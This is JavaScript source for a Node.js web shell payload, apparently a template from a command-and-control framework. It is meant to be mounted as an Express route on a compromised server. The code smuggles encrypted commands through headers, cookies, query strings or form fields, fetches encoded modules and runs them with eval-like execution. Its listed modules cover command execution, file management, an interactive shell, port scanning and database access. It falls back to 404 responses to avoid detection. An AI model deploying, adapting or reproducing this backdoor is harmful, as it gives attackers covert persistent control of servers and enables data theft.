/*
 * ws-next Node.js payload (lean core + on-demand basic modules).
 *
 * Usage:
 *   - Express / native http route:  app.all('/shell.js', require('./payload.js'));
 *   - Standalone test server:       node payload.js   (PORT env, default 3000)
 *
 * Supports basic management modules only:
 *   info, cmdexec, filemanager, taskmanager, interactive_shell, portscan, database, zip
 * Supported C2Profile chain steps:
 *   xor, rc4, base64, hex, url, gzip, json, form, aes128, aes256
 */
'use strict';

const CFG = {{config}};
const BIND_KEY = Buffer.from(String(CFG.bindKey || ''), 'base64').toString('utf8');

const http = require('http');
const os = require('os');
const zlib = require('zlib');

// ---------------------------------------------------------------------------
// Crypto / encoding chain steps
// ---------------------------------------------------------------------------

function keyBuf(b64) {
  return b64 ? Buffer.from(String(b64), 'base64') : Buffer.alloc(0);
}

const KEYS = {{keys}};

function percentEncode(data) {
  let out = '';
  for (let i = 0; i < data.length; i++) {
    const b = data[i];
    const keep = (b >= 0x61 && b <= 0x7a) || (b >= 0x41 && b <= 0x5a) ||
      (b >= 0x30 && b <= 0x39) || b === 0x2d || b === 0x5f || b === 0x2e || b === 0x7e;
    if (keep) out += String.fromCharCode(b);
    else out += '%' + (b < 16 ? '0' : '') + b.toString(16).toUpperCase();
  }
  return out;
}

function hexVal(b) {
  if (b >= 0x30 && b <= 0x39) return b - 0x30;
  if (b >= 0x61 && b <= 0x66) return b - 0x61 + 10;
  if (b >= 0x41 && b <= 0x46) return b - 0x41 + 10;
  return -1;
}

function percentDecode(data) {
  const out = [];
  for (let i = 0; i < data.length; i++) {
    const b = data[i];
    if (b === 0x25 && i + 2 < data.length) {
      const hi = hexVal(data[i + 1]);
      const lo = hexVal(data[i + 2]);
      if (hi >= 0 && lo >= 0) {
        out.push((hi << 4) | lo);
        i += 2;
        continue;
      }
    }
    out.push(b);
  }
  return Buffer.from(out);
}

{{chainHelpers}}
function stepDecode(name, data) {
  try {
    switch (name) {
{{decodeCases}}
      default: return null;
    }
  } catch (e) { return null; }
}

function stepEncode(name, data) {
  try {
    switch (name) {
{{encodeCases}}
      default: return null;
    }
  } catch (e) { return null; }
}

// ---------------------------------------------------------------------------
// Request / response channel handling
// ---------------------------------------------------------------------------

const CARRIER = {
  kind: CFG.carrier.kind,
  name: CFG.carrier.name,
  pre: keyBuf(CFG.carrier.pre),
  suf: keyBuf(CFG.carrier.suf)
};

const RESP = {
  channel: CFG.response.channel,
  name: CFG.response.name,
  prefix: keyBuf(CFG.response.prefix),
  suffix: keyBuf(CFG.response.suffix),
  wrapStart: keyBuf(CFG.response.wrapStart),
  wrapEnd: keyBuf(CFG.response.wrapEnd),
  headers: CFG.response.headers || [],
  cookies: CFG.response.cookies || [],
  code: CFG.response.code || 0
};

function readBody(req) {
  return new Promise(function (resolve) {
    if (req.__body) { resolve(req.__body); return; }
    const chunks = [];
    let done = false;
    function finish() { if (!done) { done = true; req.__body = Buffer.concat(chunks); resolve(req.__body); } }
    if (typeof req.on === 'function') {
      req.on('data', function (c) { chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(c)); });
      req.on('end', finish);
      req.on('error', finish);
      req.on('close', finish);
    }
    if (req.readableEnded) finish();
  });
}

function rawQuery(req) {
  const url = String(req.url || '');
  const q = url.indexOf('?');
  if (q < 0) return '';
  return url.slice(q + 1).split('#')[0];
}

function rawPercentParam(text, name) {
  const parts = String(text || '').split('&');
  for (let i = 0; i < parts.length; i++) {
    const part = parts[i];
    if (!part) continue;
    const eq = part.indexOf('=');
    const rawKey = eq >= 0 ? part.slice(0, eq) : part;
    const rawVal = eq >= 0 ? part.slice(eq + 1) : '';
    const key = percentDecode(Buffer.from(rawKey, 'latin1')).toString('utf8');
    if (key === name) return percentDecode(Buffer.from(rawVal, 'latin1'));
  }
  return null;
}

function cookieValue(req, name) {
  const raw = (req.headers && req.headers.cookie) || '';
  if (!raw) return null;
  const parts = raw.split(';');
  for (let i = 0; i < parts.length; i++) {
    const p = parts[i].trim();
    const eq = p.indexOf('=');
    if (eq > 0 && p.slice(0, eq) === name) return p.slice(eq + 1);
  }
  return null;
}

function extractCarrier(req, body) {
  if (CARRIER.kind === 'raw') return body;
  if (CARRIER.kind === 'form' || CARRIER.kind === 'url') {
    const text = CARRIER.kind === 'form' ? body.toString('latin1') : rawQuery(req);
    return rawPercentParam(text, CARRIER.name);
  }
  if (CARRIER.kind === 'query') {
    return percentDecode(Buffer.from(rawQuery(req), 'latin1'));
  }
  if (CARRIER.kind === 'header') {
    const key = String(CARRIER.name).toLowerCase();
    const v = req.headers ? req.headers[key] : null;
    if (v === undefined || v === null) return null;
    return percentDecode(Buffer.from(String(v), 'latin1'));
  }
  if (CARRIER.kind === 'cookie') {
    const v = cookieValue(req, CARRIER.name);
    return v === null ? null : percentDecode(Buffer.from(v, 'latin1'));
  }
  return null;
}

function stripBetween(data, prefix, suffix) {
  let start = 0;
  if (prefix && prefix.length > 0) {
    const p = data.indexOf(prefix);
    if (p < 0) return data;
    start = p + prefix.length;
  }
  let end = data.length;
  if (suffix && suffix.length > 0) {
    const p = data.indexOf(suffix, start);
    if (p >= 0) end = p;
  }
  if (end < start) return Buffer.alloc(0);
  return data.slice(start, end);
}

function stripAppends(data, startLen, endLen) {
  const total = (startLen | 0) + (endLen | 0);
  if (total <= 0) return data;
  const n = data.length - total;
  if (n < 0) return data;
  return data.slice(startLen, startLen + n);
}

function writeResponse(res, out) {
  if (!out) out = Buffer.alloc(0);
  const wrapped = Buffer.concat([RESP.wrapStart, out, RESP.wrapEnd]);
  if (RESP.code && RESP.code !== 200) res.statusCode = RESP.code;
  for (let i = 0; i < RESP.headers.length; i++) {
    const h = RESP.headers[i];
    if (h && h.length >= 2) res.setHeader(String(h[0]), String(h[1]));
  }
  for (let i = 0; i < RESP.cookies.length; i++) {
    const c = RESP.cookies[i];
    if (c && c.length >= 2) res.setHeader('Set-Cookie', String(c[0]) + '=' + String(c[1]) + '; Path=/');
  }
  if (RESP.channel === 'header') {
    res.setHeader(RESP.name, wrapped.toString('latin1'));
    res.setHeader('Content-Length', '0');
    res.end();
    return;
  }
  if (RESP.channel === 'cookie') {
    res.setHeader('Set-Cookie', RESP.name + '=' + percentEncode(wrapped) + '; Path=/');
    res.setHeader('Content-Length', '0');
    res.end();
    return;
  }
  const body = Buffer.concat([RESP.prefix, wrapped, RESP.suffix]);
  res.setHeader('Content-Length', String(body.length));
  res.end(body);
}

// ---------------------------------------------------------------------------
// Protocol helpers
// ---------------------------------------------------------------------------

function okBuf(id, data) {
  return Buffer.from(JSON.stringify({ v: 1, id: id === undefined ? null : id, ok: true, data: data }), 'utf8');
}

function errBuf(id, code, err, extra) {
  const o = { v: 1, id: id === undefined ? null : id, ok: false, code: code, err: String(err) };
  if (extra) Object.keys(extra).forEach(function (k) { o[k] = extra[k]; });
  return Buffer.from(JSON.stringify(o), 'utf8');
}

function pick(args, names) {
  if (!args) return '';
  for (let i = 0; i < names.length; i++) {
    const v = args[names[i]];
    if (v !== undefined && v !== null && String(v).length > 0) return String(v);
  }
  return '';
}

function intArg(args, name, def) {
  if (!args) return def;
  const n = Number(args[name]);
  return isFinite(n) ? Math.trunc(n) : def;
}

function boolArg(args, name, def) {
  if (!args || args[name] === undefined || args[name] === null) return def;
  const v = String(args[name]).toLowerCase();
  return v === 'true' || v === '1' || v === 'yes';
}

function isWin() { return process.platform === 'win32'; }

function fmtTime(ms) {
  const d = new Date(ms);
  function p(n) { return (n < 10 ? '0' : '') + n; }
  return d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + ' ' +
    p(d.getHours()) + ':' + p(d.getMinutes()) + ':' + p(d.getSeconds());
}

// ---------------------------------------------------------------------------
// On-demand basic module loader
// ---------------------------------------------------------------------------

const SESSIONS = new Map();
const MODULES = Object.create(null);

const MODULE_CTX = {
  pick: pick,
  intArg: intArg,
  boolArg: boolArg,
  isWin: isWin,
  fmtTime: fmtTime,
  SESSIONS: SESSIONS
};

function loadModule(name, encoded) {
  const src = zlib.gunzipSync(Buffer.from(String(encoded || ''), 'hex')).toString('utf8');
  const factory = new Function(
    'ctx', 'Buffer', 'process', 'require', 'console',
    'setTimeout', 'clearTimeout', 'setInterval', 'clearInterval', 'URL',
    'return (' + src + ')(ctx);'
  );
  const mod = factory(
    MODULE_CTX, Buffer, process, require, console,
    setTimeout, clearTimeout, setInterval, clearInterval, URL
  );
  if (!mod || typeof mod !== 'object') throw new Error('invalid module source: ' + name);
  MODULES[name] = mod;
  return mod;
}

// ---------------------------------------------------------------------------
// Dispatch / entry
// ---------------------------------------------------------------------------

async function dispatch(buf) {
  let req;
  try {
    req = JSON.parse(buf.toString('utf8'));
  } catch (e) {
    return Buffer.from(JSON.stringify({ v: 1, id: null, ok: false, code: 'BAD_REQUEST', err: String(e) }), 'utf8');
  }
  const id = req && req.id !== undefined ? req.id : null;
  try {
    const op = String((req && req.op) || '');
    if (op === 'ping') {
      let user = '';
      try { user = os.userInfo().username || ''; } catch (e) {}
      return okBuf(id, { os: os.type() + ' ' + os.release(), arch: os.arch(), user: user, hostname: os.hostname(), node: process.version });
    }
    if (op === 'asset') {
      const name = String(req.module || req.name || '');
      if (!req.data) return okBuf(id, { success: true, loaded: Object.keys(MODULES) });
      try {
        loadModule(name, req.data);
        return okBuf(id, { success: true, module: name });
      } catch (e) {
        return errBuf(id, 'MODULE_LOAD_FAILED', String(e && e.message || e));
      }
    }
    if (op === 'call') {
      let module = String(req.module || '');
      let method = String(req.method || 'handle');
      if (module === 'filemanager') module = 'fileman';
      if (module === 'zip_list') { module = 'zip'; method = 'list'; }
      else if (module === 'zip_compress') { module = 'zip'; method = 'compress'; }
      else if (module === 'zip_extract') { module = 'zip'; method = 'extract'; }
      else if (module === 'port_scan' || module === 'port_scanner') { module = 'portscan'; if (method === 'handle' || method === 'run') method = 'scan'; }
      else if (module === 'taskmanager_linux' || module === 'taskmanager_win_x64' || module === 'taskmanager_win_x86' || module === 'process_list') module = 'taskmanager';
      let mod = MODULES[module];
      if (!mod && typeof req.data === 'string' && req.data.length > 0) {
        try {
          mod = loadModule(module, req.data);
        } catch (e) {
          return errBuf(id, 'MODULE_LOAD_FAILED', String(e && e.stack || e));
        }
      }
      if (!mod) return errBuf(id, 'MODULE_NOT_FOUND', 'module not loaded: ' + String(req.module || ''));
      if (typeof mod[method] !== 'function') return errBuf(id, 'METHOD_NOT_FOUND', 'unknown method: ' + module + '.' + method);
      const args = req.args && typeof req.args === 'object' ? req.args : {};
      const data = await mod[method](args);
      return okBuf(id, data);
    }
    return errBuf(id, 'BAD_OP', 'unknown op: ' + op);
  } catch (e) {
    return errBuf(id, 'INTERNAL', String(e && e.stack || e));
  }
}

async function handle(req, res, next) {
  let passed = false;
  try {
    const body = await readBody(req);
    let data = extractCarrier(req, body);
    if (!data || data.length === 0) { pass(next, res); return; }
    data = stripBetween(data, CARRIER.pre, CARRIER.suf);
    data = stripAppends(data, CFG.stripStart, CFG.stripEnd);
    if (!data || data.length === 0) { pass(next, res); return; }
    for (let i = 0; i < CFG.reqSteps.length; i++) {
      data = stepDecode(CFG.reqSteps[i], data);
      if (data === null) { pass(next, res); return; }
    }
    let response = await dispatch(data);
    if (response === null) { pass(next, res); return; }
    for (let i = 0; i < CFG.respSteps.length; i++) {
      response = stepEncode(CFG.respSteps[i], response);
      if (response === null) { pass(next, res); return; }
    }
    passed = true;
    writeResponse(res, response);
  } catch (e) {
    if (!passed) pass(next, res);
  }
}

function pass(next, res) {
  if (typeof next === 'function') {
    try { next(); return; } catch (e) {}
  }
  try { res.statusCode = 404; res.end(); } catch (e) {}
}

function handler(req, res, next) {
  handle(req, res, next);
}

module.exports = handler;
module.exports.handler = handler;

if (require.main === module) {
  const port = parseInt(process.env.PORT || '3000', 10) || 3000;
  const host = process.env.HOST || '127.0.0.1';
  http.createServer(function (req, res) { handle(req, res); }).listen(port, host, function () {
    console.log('node service listening on http://' + host + ':' + port);
  });
}
